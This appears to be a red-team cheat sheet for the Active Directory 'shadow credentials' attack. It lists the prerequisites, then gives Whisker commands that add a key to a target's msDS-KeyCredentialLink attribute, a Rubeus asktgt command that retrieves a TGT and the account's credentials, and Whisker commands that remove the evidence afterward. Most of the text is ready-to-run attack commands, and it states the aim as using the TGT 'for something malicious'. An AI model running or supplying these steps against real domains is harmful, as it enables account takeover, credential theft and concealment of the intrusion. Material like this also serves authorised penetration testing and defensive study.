This technique requires the following:

* At least one Windows Server 2016 Domain Controller.
* A digital certificate for Server Authentication installed on the Domain Controller.
* Windows Server 2016 Functional Level in Active Directory.
* Compromise an account with the delegated rights to write to the `msDS-KeyCredentialLink` attribute of the target object.

* High level overview of attack is you write to `msDS-KeyCredentialLink` attribute of the target attribute and add shadow credentials for that account. 
    * Shadow credential 
* Then the target account is used to retrieve it's TGT.
* Then use the TGT for something malicious. 

# Step One - Whisker

https://github.com/eladshamir/Whisker

* List keys that are already present for a target.

```
Whisker.exe list /target:<target>
```

* Add a new key pair to the target:

```
whisker.exe add /target:<target>
```

* Confirm the `msDS-KeyCredentialLink` was written to:

```
get-netcomputer <target>
```

# Step two - Rubeus

* Run the Rubeus command detailed by Whisker 

```
Rubeus.exe asktgt /user:<target> /certificate:<certificate> /password:<password> /domain:<domain> /dc:<dc> /getcredentials /show /nowrap
```

# Step three - Clean up

* Get the deviceID:

```
Whisker.exe list /target:<target>
```

* Remove it:

```
Whisker.exe remove /target:<target> /deviceid:<deviceid>
```
